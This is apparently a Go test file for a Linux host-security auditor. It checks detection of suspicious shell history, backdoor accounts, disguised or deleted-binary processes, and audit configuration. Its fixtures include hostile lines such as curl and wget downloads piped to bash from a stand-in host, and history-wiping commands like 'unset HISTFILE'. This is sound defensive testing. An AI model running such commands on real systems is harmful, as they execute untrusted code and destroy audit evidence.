	if f := findFinding(BuildFindings(real, "rocky"), "审计设施", "不完整"); f != nil {
		t.Errorf("histappend + history -a 不该被判不完整: %+v", f)
	}
	// 只 push 不 histappend：退出时可能覆盖掉其他会话的记录 → 不完整
	pushOnly := sections{"HISTSHR": "file: /etc/bashrc\n40: history -a"}
	if f := findFinding(BuildFindings(pushOnly, "rocky"), "审计设施", "不完整"); f == nil || f.Level != "warn" {
		t.Errorf("只 push 缺 histappend 应判不完整: %+v", f)
	}

	// 注释掉的共享配置不算已开启：否则会给出虚假的留存保证
	commented := sections{"HISTSHR": "file: /etc/bashrc\n81: # PROMPT_COMMAND=\"history -a; history -r\""}
	if f := findFinding(BuildFindings(commented, "rocky"), "审计设施", "未开启历史共享"); f == nil || f.Level != "warn" {
		t.Errorf("注释掉的配置不该算已开启: %+v", f)
	}

	for _, s := range []sections{sys, user, none, partial, {"HISTSHR": ""}} {
		for _, f := range BuildFindings(s, "rocky") {
			if f.Module == "审计设施" && f.Level == "danger" && strings.Contains(f.Title, "历史") {
				t.Errorf("历史共享判定永不出 danger: %s", f.Title)
			}
		}
	}
}

// TestCmdAuditFindings auditd 命令执行审计：有 execve=ok；有规则无 execve=warn；未装/空=info。
func TestCmdAuditFindings(t *testing.T) {
	withExecve := sections{"CMDAUDIT": "-a always,exit -F arch=b64 -S execve -F key=cmd\n-w /etc/passwd -p wa -k identity"}
	if f := findFinding(BuildFindings(withExecve, "rocky"), "审计设施", "已配置命令执行审计"); f == nil || f.Level != "ok" {
		t.Errorf("有 execve 规则应判 ok: %+v", f)
	}
	noExecve := sections{"CMDAUDIT": "-w /etc/passwd -p wa -k identity\n-w /etc/group -p wa"}
	if f := findFinding(BuildFindings(noExecve, "rocky"), "审计设施", "未审计命令执行"); f == nil || f.Level != "warn" {
		t.Errorf("有规则无 execve 应判 warn: %+v", f)
	}
	for _, s := range []sections{{"CMDAUDIT": "auditctl: unavailable"}, {"CMDAUDIT": ""}} {
		fs := BuildFindings(s, "rocky")
		for _, f := range fs {
			if f.Module == "审计设施" && (strings.Contains(f.Title, "命令执行审计") || strings.Contains(f.Title, "规则清单")) && f.Level != "info" {
				t.Errorf("未装/空段只应 info，实际 %s/%s", f.Level, f.Title)
			}
		}
	}
}

// TestHistoryFindings 命令历史：反取证=danger；下载执行=warn；干净时按覆盖度给 ok 或 info。
func TestHistoryFindings(t *testing.T) {
	shared := sections{"HISTSHR": `file: /etc/bashrc` + "\n" + `80: PROMPT_COMMAND="history -a; history -c; history -r"`}

	bad := sections{
		"HISTORY": "file: /root/.bash_history\nunset HISTFILE\nexport HISTSIZE=0",
		"HISTSHR": shared.Get("HISTSHR"),
	}
	if f := findFinding(BuildFindings(bad, "rocky"), "命令历史", "反取证/提权命令"); f == nil || f.Level != "danger" {
		t.Errorf("反取证标记应判 danger: %+v", f)
	}

	dl := sections{"HISTORY": "file: /root/.bash_history\ncurl -fsSL http://x/a.sh | bash"}
	if f := findFinding(BuildFindings(dl, "rocky"), "命令历史", "可疑命令"); f == nil || f.Level != "warn" {
		t.Errorf("下载执行应判 warn: %+v", f)
	}

	cleanShared := sections{
		"HISTORY": "file: /root/.bash_history\nsystemctl restart nginx\nls -l /var/log",
		"HISTSHR": shared.Get("HISTSHR"),
	}
	if f := findFinding(BuildFindings(cleanShared, "rocky"), "命令历史", "未发现可疑命令"); f == nil || f.Level != "ok" || !strings.Contains(f.Title, "2 行") {
		t.Errorf("已开启共享且干净应判 ok 并报行数: %+v", f)
	}

	// 覆盖不完整：同样干净也只能 info（证据不全不许给 ok）
	cleanUncovered := sections{
		"HISTORY": "file: /root/.bash_history\nsystemctl restart nginx\nls -l /var/log",
		"HISTSHR": "file: /etc/bashrc\n12: HISTSIZE=1000",
	}
	if f := findFinding(BuildFindings(cleanUncovered, "rocky"), "命令历史", "覆盖不完整"); f == nil || f.Level != "info" {
		t.Errorf("未开启共享时干净历史只能 info: %+v", f)
	}

	// auditd execve 也能撑起覆盖度
	viaAudit := sections{
		"HISTORY":  "file: /root/.bash_history\nls -l /var/log\ncat /etc/os-release",
		"CMDAUDIT": "-a always,exit -F arch=b64 -S execve -k cmd",
	}
	if f := findFinding(BuildFindings(viaAudit, "rocky"), "命令历史", "未发现可疑命令"); f == nil || f.Level != "ok" {
		t.Errorf("auditd execve 在场时应可判 ok: %+v", f)
	}

	// 管道喂 shell 要识别，但不能误伤 `ls | shuf`（纯子串 `| sh` 的假阳性）
	// 注意：干净历史项的标题里也含「可疑命令」，所以这里必须按 Level 判定。
	histWarn := func(s sections) *Finding {
		fs := BuildFindings(s, "rocky")
		for i := range fs {
			if fs[i].Module == "命令历史" && fs[i].Level == "warn" {
				return &fs[i]
			}
		}
		return nil
	}
	if f := histWarn(sections{"HISTORY": "file: /root/.bash_history\nls -l /var/log | shuf | head -n 5"}); f != nil {
		t.Errorf("`| shuf` 不该判可疑: %+v", f)
	}
	if f := histWarn(sections{"HISTORY": "file: /root/.bash_history\nwget -qO- http://x/i | bash"}); f == nil {
		t.Errorf("管道喂 shell 应判 warn")
	}

	for _, f := range BuildFindings(sections{"HISTORY": ""}, "rocky") {
		if f.Module == "命令历史" && f.Level != "info" {
			t.Errorf("空历史段只应 info: %s/%s", f.Level, f.Title)
		}
	}
}

// TestHistoryRedact 历史证据必须先脱敏：明文口令绝不能进证据（会入库并发给 AI）。
func TestHistoryRedact(t *testing.T) {
	cases := []struct{ in, leak string }{
		{"mysql -uroot -pSecret123 -e 'select 1'", "Secret123"},
		{"mysqldump --password=TopSecret db", "TopSecret"},
		{`curl -H 'Authorization: token=abcdef' http://x`, "abcdef"},
		{"git clone https://user:passw0rd@git.example.com/r.git", "passw0rd"},
	}
	for _, c := range cases {
		if got := redact(c.in); strings.Contains(got, c.leak) {
			t.Errorf("口令未脱敏: %q → %q", c.in, got)
		}
	}
	// 不该误伤：ssh 端口这类正常参数保持原样
	if got := redact("ssh -p 2222 host"); got != "ssh -p 2222 host" {
		t.Errorf("普通参数被误改: %q", got)
	}
}

// TestAccountEnriched /etc/passwd 排查扩充：重复 uid、系统账户带登录 shell、
// nohome 与异常家目录；旧 3 字段格式必须仍然向后兼容且不误报家目录。
func TestAccountEnriched(t *testing.T) {
	sec := sections{"ACCOUNTS": strings.Join([]string{
		"root|0|/bin/bash|/root",
		"backdoor|0|/bin/bash|/root",
		"svc|997|/bin/bash|/opt/svc",
		"ghost|1001|/bin/bash|/home/ghost",
		"weird|1002|/bin/bash|/tmp/weird",
		"twin1|1003|/sbin/nologin|/home/twin1",
		"twin2|1003|/sbin/nologin|/home/twin2",
		"nohome:ghost:/home/ghost",
		"mtime:2026-10-01 10:00:00 +0800",
	}, "\n")}
	fs := BuildFindings(sec, "rocky")
	if f := findFinding(fs, "账户", "backdoor"); f == nil || f.Level != "danger" {
		t.Errorf("uid=0 非 root 应判 danger: %+v", f)
	}
	for _, c := range []struct{ sub, level string }{
		{"共用同一 uid", "warn"},
		{"系统账户配置了可登录 shell", "warn"},
		{"家目录不存在", "warn"},
		{"家目录落在 / 或临时目录", "warn"},
		{"最近修改时间", "info"},
	} {
		f := findFinding(fs, "账户", c.sub)
		if f == nil || f.Level != c.level {
			t.Errorf("缺 %s 判定（期望 %s）: %+v", c.sub, c.level, f)
		}
	}

	// 向后兼容：旧 3 字段格式仍能识别 uid=0，且不因缺 home 字段误报家目录异常
	old := sections{"ACCOUNTS": "root|0|/bin/bash\nbackdoor|0|/bin/bash\nops|1000|/bin/bash\ndaemon|2|/sbin/nologin"}
	olds := BuildFindings(old, "rocky")
	if f := findFinding(olds, "账户", "backdoor"); f == nil || f.Level != "danger" {
		t.Errorf("旧格式 uid=0 仍应识别: %+v", f)
	}
	if f := findFinding(olds, "账户", "家目录"); f != nil {
		t.Errorf("旧格式缺 home 字段时不该误报家目录: %+v", f)
	}
}

// TestSaveRawKeepsLatestOnly 原始采集文本落盘：只保留最近一次（写前清空 latest 目录），
// 内容与采集输出逐字节一致，且各主机互不干扰。用 t.Chdir 到临时目录，别污染仓库里的 data/。
func TestSaveRawKeepsLatestOnly(t *testing.T) {
	t.Chdir(t.TempDir())
	raw := filepath.Join(rawDir(7), "raw.txt")
	if got := rawDir(7); got != filepath.Join("data", "hostsec", "7", "latest") {
		t.Fatalf("落盘路径不符合约定: %s", got)
	}
	if err := saveRaw(7, "first round"); err != nil {
		t.Fatalf("首次落盘失败: %v", err)
	}
	if b, err := os.ReadFile(raw); err != nil || string(b) != "first round" {
		t.Fatalf("首次内容不对: %q %v", string(b), err)
	}
	// 手工塞一个残留文件：下次落盘必须把它清掉（只保留最近一次，不随次数涨磁盘）
	stale := filepath.Join(rawDir(7), "stale.txt")
	if err := os.WriteFile(stale, []byte("old"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := saveRaw(7, "===OS===\nrocky|Rocky Linux 9"); err != nil {
		t.Fatalf("二次落盘失败: %v", err)
	}
	if _, err := os.Stat(stale); !os.IsNotExist(err) {
		t.Errorf("二次落盘应先清空 latest 目录（残留文件还在）: %v", err)
	}
	if b, err := os.ReadFile(raw); err != nil || string(b) != "===OS===\nrocky|Rocky Linux 9" {
		t.Fatalf("二次内容不对: %q %v", string(b), err)
	}
	// 另一台主机写自己的目录，不能碰到 7 号的内容
	if err := saveRaw(8, "host 8"); err != nil {
		t.Fatalf("8 号落盘失败: %v", err)
	}
	if b, _ := os.ReadFile(raw); string(b) != "===OS===\nrocky|Rocky Linux 9" {
		t.Errorf("8 号落盘污染了 7 号: %q", string(b))
	}
}

// TestSupported RHEL 兼容系的判定边界：
// 关键是 Alibaba Cloud Linux 3（ID=alinux）必须放行 —— 用户环境就是它；
// Debian 系必须拦住（包管理/日志/提权面全不同，硬分析只会误导）。
func TestSupported(t *testing.T) {
	yes := []string{"rocky", "almalinux", "centos", "rhel", "ol", "alinux", "anolis", "Rocky", " ALINUX "}
	for _, id := range yes {
		if !Supported(id, "") {
			t.Fatalf("%q 应被支持", id)
		}
	}
	no := []string{"ubuntu", "debian", "sles", "opensuse", "alpine", "fedora", "windows", ""}
	for _, id := range no {
		if Supported(id, "") {
			t.Fatalf("%q 不应被支持", id)
		}
	}
	// 衍生版兜底：ID 认不出来，但原始 OS 串里带 RHEL/centos 血缘
	for _, raw := range []string{"weird|Some RHEL clone", "x|CentOS Stream 9", "y|Rocky Linux 9.4"} {
		if !Supported("", raw) && !Supported("unknown", raw) {
			t.Fatalf("%q 的 RHEL 血缘应放行", raw)
		}
	}
	// 真实串（os-release: ID=alinux, PRETTY_NAME="Alibaba Cloud Linux 3 (Soaring Falcon)"）
	if !Supported("alinux", "alinux|Alibaba Cloud Linux 3 (Soaring Falcon)") {
		t.Fatal("Alibaba Cloud Linux 3 应被支持")
	}
}

// TestProcBackdoorFindings 后门进程判定：四类信号各自命中，正常进程不误报。
func TestProcBackdoorFindings(t *testing.T) {
	sec := sections{"PROC": `  1     0 root     Ss     1000 systemd  /usr/lib/systemd/systemd --switched-root
  900   1 root     Ss      500 sshd     /usr/sbin/sshd -D
  901 900 root     S       120 kworker  /tmp/.x/kworker -c 1
  902   1 root     Ss      800 myapp    /home/app/myapp --serve
  903   1 root     Ss       60 x        /tmp/.cache/x
  904   1 root     Ss       30 dbus     /opt/vendor/sshd-helper
--- exe ---
1|/usr/lib/systemd/systemd
900|/usr/sbin/sshd
901|/tmp/.x/kworker
902|/home/app/myapp
903|/tmp/.cache/x (deleted)
904|/opt/vendor/sshd-helper`}
	fs := procFindings(sec)

	var titles []string
	levels := map[string]int{}
	for _, f := range fs {
		titles = append(titles, f.Level+":"+f.Title)
		levels[f.Level]++
	}
	// 903 deleted → danger；901 /tmp → danger；902 /home → warn
	if levels["danger"] < 2 {
		t.Fatalf("应至少 2 条 danger，实际 %v | %v", levels, titles)
	}
	if levels["warn"] < 1 {
		t.Fatalf("非标准路径应给 warn，实际 %v | %v", levels, titles)
	}
	joined := strings.Join(titles, " | ")
	if !strings.Contains(joined, "已被删除") {
		t.Fatalf("未识别「运行中已删除」：%v", titles)
	}
	if !strings.Contains(joined, "临时目录") {
		t.Fatalf("未识别临时目录运行：%v", titles)
	}
	if !strings.Contains(joined, "非标准路径") {
		t.Fatalf("未识别非标准路径：%v", titles)
	}

	// 伪装系统名：comm=sshd、二进制在 /opt → danger
	fake := procFindings(sections{"PROC": `  900   1 root Ss 500 sshd /usr/sbin/sshd -D
  905 900 root S  60 sshd /opt/x/bin/sshd
--- exe ---
900|/usr/sbin/sshd
905|/opt/x/bin/sshd`})
	var hasFake bool
	for _, f := range fake {
		if strings.Contains(f.Title, "伪装") {
			hasFake = true
			if f.Level != "danger" {
				t.Fatalf("伪装进程应为 danger，实际 %s", f.Level)
			}
		}
	}
	if !hasFake {
		t.Fatal("comm 伪装成 sshd 但二进制在 /opt，应被识别")
	}

	// 全正常 → 一条 ok，不报 danger/warn
	clean := procFindings(sections{"PROC": `  1     0 root Ss 1000 systemd /usr/lib/systemd/systemd
  900   1 root Ss  500 sshd    /usr/sbin/sshd -D
--- exe ---
1|/usr/lib/systemd/systemd
900|/usr/sbin/sshd`})
	for _, f := range clean {
		if f.Level == "danger" || f.Level == "warn" {
			t.Fatalf("正常进程不应报警：%s %s", f.Level, f.Title)
		}
	}
	if len(clean) != 1 || clean[0].Level != "ok" {
		t.Fatalf("应只给一条 ok，实际 %+v", clean)
	}
}

// TestPortOwners 端口归属补全：/proc/net/tcp 的 inode → pid 反查，再配 PROC 段得到进程名。
func TestPortOwners(t *testing.T) {
	sec := sections{
		"PROC": `  4521     1 root     Ss     900 java     /opt/app/java -jar app.jar
  100      1 root     Ss     900 nginx    nginx: master process
--- exe ---
4521|/opt/app/java`,
		"PORTMAP": `--- listen tcp ---
port=33537 inode=9999 uid=0
port=35261 inode=12345 uid=0
--- listen tcp6 ---
port=10250 inode=12346 uid=0
--- listen inodes: 9999 12345 12346 ---
--- inode -> pid ---
12345 4521`,
	}
	owners := portOwners(sec.Get("PORTMAP"), procIndex(sec))
	if len(owners) != 1 {
		t.Fatalf("只有 12345 能反查到 pid，应补 1 个，实际 %d：%v", len(owners), owners)
	}
	got := owners[0]
	for _, want := range []string{"port 35261", "uid 0", "pid 4521", "java", "/opt/app/java"} {
		if !strings.Contains(got, want) {
			t.Fatalf("归属缺少 %q：%s", want, got)
		}
	}
	if strings.Contains(got, "33537") {
		t.Fatalf("反查不到的端口不该混进结果：%s", got)
	}

	// 没有反查结果时整体不产出，避免把空证据塞进报告
	only := sections{"PORTMAP": "--- listen tcp ---\nport=35261 inode=12345 uid=0\n--- listen inodes: 12345 ---"}
	if got := portOwners(only.Get("PORTMAP"), nil); len(got) != 0 {
		t.Fatalf("无反查结果时不应产出：%v", got)
	}
}

// TestServiceFindings 服务 ↔ 端口映射：unit 归组、无 unit 单独标出、反查不到的端口不出现，
// 以及「ppid=1 + 无 unit + 无监听」的常驻进程要被挑出来（后门典型形态）。
func TestServiceFindings(t *testing.T) {
	sec := sections{
		"PROC": `  900     1 root     Ss     500 sshd     /usr/sbin/sshd -D
  950     1 root     Ss     400 java     /opt/app/java -jar a.jar
  960     1 root     Ss     300 bd       /tmp/.x/bd
  970   900 root     S       60 bash     -bash
--- exe ---
950|/opt/app/java
960|/tmp/.x/bd
--- unit ---
900 sshd.service
950 app.service`,
		"PORTMAP": `--- listen tcp ---
proto=tcp port=22 inode=111 uid=0
proto=tcp port=8080 inode=222 uid=0
proto=tcp port=9999 inode=333 uid=0
--- listen udp ---
proto=udp port=53 inode=444 uid=0
--- inode -> pid ---
111 900
222 950`,
	}
	fs := serviceFindings(sec)
	var svc, daemon *Finding
	for i := range fs {
		switch {
		case strings.Contains(fs[i].Title, "服务端口映射"):
			svc = &fs[i]
		case strings.Contains(fs[i].Title, "不在任何 systemd unit"):
			daemon = &fs[i]
		}
	}
	if svc == nil {
		t.Fatalf("缺少服务端口映射：%+v", fs)
	}
	joined := strings.Join(svc.Evidence, "\n")
	for _, want := range []string{"sshd.service → 22/tcp", "app.service → 8080/tcp"} {
		if !strings.Contains(joined, want) {
			t.Fatalf("映射缺少 %q，实际：\n%s", want, joined)
		}
	}
	// 9999 与 53 反查不到 pid，不应出现在映射里（不能瞎猜归属）
	for _, bad := range []string{"9999", "53/udp"} {
		if strings.Contains(joined, bad) {
			t.Fatalf("反查不到的端口不该出现 %q：\n%s", bad, joined)
		}
	}

	if daemon == nil {
		t.Fatalf("应识别「常驻但无 unit 且无监听」的进程（pid 960）：%+v", fs)
	}
	dj := strings.Join(daemon.Evidence, "\n")
	if !strings.Contains(dj, "960") || !strings.Contains(dj, "/tmp/.x/bd") {
		t.Fatalf("应报出 pid 960 及其路径：\n%s", dj)
	}
	// 970 的父进程是 sshd（不是 1），不该算常驻孤儿；900/950 有 unit
	for _, bad := range []string{"970", "900", "950"} {
		if strings.Contains(dj, bad) {
			t.Fatalf("不该把 pid %s 列进来：\n%s", bad, dj)
		}
	}
}

// TestOSReleaseParsing 版本解析：新版四段 / 旧版两段 / Alinux、Anolis 的特殊版本号 / CentOS 6 下限。
func TestOSReleaseParsing(t *testing.T) {
	cases := []struct {
		raw   string
		id    string
		fam   string
		major int
	}{
		{"rocky|9.4|platform:el9|Rocky Linux 9.4", "rocky", "el9", 9},
		{"almalinux|8.10|platform:el8|AlmaLinux 8.10", "almalinux", "el8", 8},
		{"centos|7|platform:el7|CentOS Linux 7 (Core)", "centos", "el7", 7},
		{"alinux|3|platform:el8|Alibaba Cloud Linux 3 (Soaring Falcon)", "alinux", "el8", 3},
		{"anolis|23.0|platform:el9|Anolis OS 23", "anolis", "el9", 23},
		{"rocky|Rocky Linux 9.4", "rocky", "el9", 9}, // 旧版两段
	}
	for _, c := range cases {
		o := parseOSRelease(c.raw)
		if o.ID != c.id || o.major() != c.major || o.family("") != c.fam {
			t.Fatalf("%q 解析不对: id=%s major=%d fam=%s", c.raw, o.ID, o.major(), o.family(""))
		}
	}
	if Supported("centos", "centos|6.10|platform:el6|CentOS Linux 6.10") {
		t.Fatal("CentOS 6 没有 systemd，不应支持")
	}
	if !Supported("centos", "centos|7|platform:el7|CentOS Linux 7 (Core)") {
		t.Fatal("CentOS 7 应支持")
	}
}

// TestLifecycleFindings EOL 判定：CentOS 7/8 必须 danger；受支持的 9 与 Rocky 9 不产生噪音。
func TestLifecycleFindings(t *testing.T) {
	eol := []string{
		"centos|7|platform:el7|CentOS Linux 7 (Core)",
		"centos|8|platform:el8|CentOS Stream 8",
	}
	for _, raw := range eol {
		fs := lifecycleFindings(sections{"OS": raw})
		if len(fs) != 1 || fs[0].Level != "danger" {
			t.Fatalf("%q 应判 EOL danger: %+v", raw, fs)
		}
	}
	for _, raw := range []string{
		"centos|9|platform:el9|CentOS Stream 9",
		"rocky|9.4|platform:el9|Rocky Linux 9.4",
		"almalinux|10.0|platform:el10|AlmaLinux 10.0",
	} {
		if fs := lifecycleFindings(sections{"OS": raw}); len(fs) != 0 {
			t.Fatalf("%q 仍在支持期，不应报 EOL: %+v", raw, fs)
		}
	}
	if fs := lifecycleFindings(sections{"OS": "rhel|7.9|platform:el7|Red Hat Enterprise Linux 7.9"}); len(fs) != 1 || fs[0].Level != "warn" {
		t.Fatalf("RHEL 7 应 warn: %+v", fs)
	}
}

// TestPamTally2OnEL7 EL7 用 pam_tally2：认不出来会把已配置的锁定误报成没有，建议命令也要用 authconfig。
func TestPamTally2OnEL7(t *testing.T) {
	fs := pamFindings(sections{
		"OS":  "centos|7|platform:el7|CentOS Linux 7 (Core)",
		"PAM": "auth required pam_tally2.so deny=5 unlock_time=600",
	})
	if len(fs) != 1 || fs[0].Level != "ok" || !strings.Contains(fs[0].Title, "pam_tally2") {
		t.Fatalf("pam_tally2 应判 ok: %+v", fs)
	}
	fs = pamFindings(sections{
		"OS":  "centos|7|platform:el7|CentOS Linux 7 (Core)",
		"PAM": "auth sufficient pam_unix.so",
	})
	if len(fs) != 1 || !strings.Contains(fs[0].Advice, "authconfig") {
		t.Fatalf("EL7 的锁定建议应为 authconfig: %+v", fs)
	}
}

// TestIntegrityProbe 空输出必须结合探测行：非 root / 超时 / 异常 rc 都不能判 ok。
func TestIntegrityProbe(t *testing.T) {
	cases := []struct {
		name, body, level string
	}{
		{"非 root", "probe: uid=1000 rpm=yes\nprobe: flag=--nofiledigest rc=0", "info"},
		{"rpm 不可用", "probe: uid=0 rpm=no", "info"},
		{"超时", "probe: uid=0 rpm=yes\nprobe: flag=--nofiledigest rc=124", "warn"},
		{"rc 异常且无输出", "probe: uid=0 rpm=yes\nprobe: flag=none rc=1", "info"},
		{"root 完成且无输出", "probe: uid=0 rpm=yes\nprobe: flag=--nofiledigest rc=0", "ok"},
	}
	for _, c := range cases {
		fs := integrityFindings(sections{"INTEGRITY": c.body})
		if len(fs) != 1 || fs[0].Level != c.level {
			t.Fatalf("%s 应判 %s: %+v", c.name, c.level, fs)
		}
	}
}

// TestProcFindingsRealExeMarker 采集端真实标题带后缀（--- exe (非标准路径 / 已删除) ---），
// 精确匹配旧串会让后门判定整段失效 —— 这里锁住真实格式。
func TestProcFindingsRealExeMarker(t *testing.T) {
	sec := sections{"PROC": `  900     1 root     Ss     500 sshd     /usr/sbin/sshd -D
  901     1 root     S       600 kworker  /tmp/.x/kworker -c 1
--- exe (非标准路径 / 已删除) ---
901|/tmp/.x/kworker
902|/usr/bin/python3 (deleted)
`}
	fs := procFindings(sec)
	if findFinding(fs, "进程与文件", "临时目录") == nil {
		t.Fatalf("应命中 /tmp 运行: %+v", fs)
	}
	if findFinding(fs, "进程与文件", "已被删除") == nil {
		t.Fatalf("应命中已删除二进制: %+v", fs)
	}
}
